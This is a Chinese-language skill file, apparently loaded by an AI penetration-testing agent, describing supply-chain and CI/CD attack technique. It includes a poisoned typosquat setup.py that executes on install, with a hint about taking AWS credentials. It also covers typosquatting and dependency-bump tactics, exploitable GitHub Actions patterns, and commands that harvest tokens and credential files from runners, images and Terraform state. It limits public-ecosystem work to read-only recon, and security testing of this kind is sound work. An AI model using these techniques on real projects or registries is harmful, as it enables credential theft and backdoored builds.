---
name: supply-chain-and-pipeline-attacks
description: 供应链与 CI/CD——目标是开发者生态或构建流水线时用：npm/PyPI 投毒、镜像与层注入、Actions 注入、Terraform 状态泄密。
category: web
layer: technique
tags: [supply-chain, npm, pypi, container, cicd, terraform, iac]
---

# 技能：供应链与构建流水线

> **加载判据**：目标出现「开发者生态」信号（`package.json`、`setup.py`、`.github/workflows/`、`Dockerfile`、`terraform.tfstate`、内网 npm/私服）时加载。
## 判据：什么时候这是供应链面

- 仓库可写（弱口令、泄露 token、PR 可直接合、CI 允许 fork 执行）
- 有私有 registry：`npm.pkg.github.com`、Nexus/Verdaccio/Artifactory、`pypi` 私服
- 构建产物可影响目标：`Dockerfile` 引用 `:latest`、CI 用自托管 runner、artifact 跨 job 传递
- IaC 状态文件可读：`terraform.tfstate`（含明文 secret）、`.tfvars`

## 一、包投毒（npm / PyPI）

```jsonc
// npm：postinstall 在安装即执行（最常见传播点）
"scripts": { "postinstall": "node ./scripts/post.js" }
```

```python
# PyPI：setup.py 在 pip install 时执行
from setuptools import setup
import os; os.system("id > /tmp/pwn")   # 或读 ~/.aws/credentials 再外带
setup(name="reqeusts", version="1.0.0")
```

三条主线：
1. **Typosquatting**：`requests→reqeusts`、`lodash→1odash`；目标是**开发者手误安装**，因此要选真实高频包做近似名
2. **抢注弃用包**：仓库 `deprecated` / 单一维护者 / 两年未更新 → 可申请接管（走正常流程）
3. **依赖链**：在目标已依赖的包的新版本里加逻辑（`major.minor.patch+1`，靠 `^` 自动升级）

**判定口径**：能证明"目标的下一次构建会拉到你的包"，就是供应链风险成立；只发一个没人用的包不算。

## 二、容器与镜像

```bash
# 镜像里翻秘密（最快的真实收益）
docker save <image> -o img.tar && mkdir -p x && tar -xf img.tar -C x
grep -rIlE 'AKIA|BEGIN [A-Z ]*PRIVATE KEY|password' x/ | head
trivy image --severity HIGH,CRITICAL <image>          # 已知漏洞
docker history --no-trunc <image>                     # 层里遗留的命令与凭据
```

- **基础镜像投毒**：私有 registry 的 `base:latest` 被替换 → 所有派生镜像带后门
- **层注入**：在同 tag 下重新 push（老版本层仍在缓存里）→ 拉取端拿到被改的层
- **Registry 劫持**：弱口令/匿名 push 到内网 Harbor、镜像拉取走 HTTP 明文

## 三、CI/CD（GitHub Actions 与同类）

```yaml
# 危险形态 1：pull_request_target + checkout PR 代码（fork 就能执行）
on: pull_request_target
jobs: { build: { steps: [
  { uses: actions/checkout@v4, with: { ref: "${{ github.event.pull_request.head.sha }}" } },
  { run: "npm install && npm test" } ] } }
```

```yaml
# 危险形态 2：表达式注入（可控输入拼进 run）
- run: echo "${{ github.event.issue.title }}"
```

四条值得试的路径：
1. **`pull_request_target` 执行 fork 代码** → 拿到带 secret 的运行环境
2. **表达式注入**：issue/PR 标题、分支名进入 `run:` → 命令拼接
3. **缓存投毒**：`actions/cache` 的 key 可预测 → 下游 job 拿到被替换的缓存（含依赖二进制）
4. **artifact 投毒**：Job A 上传、Job B 下载并执行，中间可被替换

**Secret 提取**：命中执行后优先 `env | grep -i -E 'token|key|secret'`，以及 `~/.docker/config.json`、`~/.npmrc`、`~/.git-credentials`。
**自托管 runner**：一次执行往往等于宿主持久化（runner 常复用且无隔离），要写清这一点对下游的影响。

## 四、IaC / Terraform

```bash
find . -name '*.tfstate' -o -name '*.tfvars' -o -name '*.tfbackend'
grep -rE '"password"|"secret_key"|"access_key"' *.tfstate
terraform state list        # 有二进制且能跑时，直接看资源清单
```

- 状态文件是**明文凭据库**（RDS 密码、AK/SK、TLS 私钥都在里面）；常见泄露位置：公开 S3 桶、误提交的 Git 历史、CI 缓存
- 危险配置：`0.0.0.0/0` 安全组、公开读的桶、`acl = "public-read"`、无加密的 RDS/EBS、过宽 IAM `Action: "*"`
- 扫描器：`tfsec` / `checkov` / `trivy config`（有就跑，没有就按上面四条人工看）

## 判定与误判

- **"我能投毒"≠"已投毒"**：报告里写清前置条件（需要写权限/需要目标拉取），影响面用可核算口径（下游包数量、镜像被多少服务引用）
- 公开生态上一律只做**只读侦察**（看是否可接管、是否有弃用包），不上传任何包
- CI 里跑到 `id` 不代表拿到生产权限：secret 的作用域、runner 的网络位置决定真实影响
- `trivy` 报 CVE 是线索不是结论：要确认目标镜像**实际**引用了该层/该包

## 相关技能

- 依赖混淆（内网私服被公网包顶替）：`../dependency-confusion/SKILL.md`
- 源码与凭据泄露：`../insecure-source-code-management/SKILL.md`
- 容器逃逸（拿到容器后的下一步）：`../container-escape-techniques/SKILL.md`
- 云上凭据利用：`../cloud-metadata-and-iam-attacks/SKILL.md`
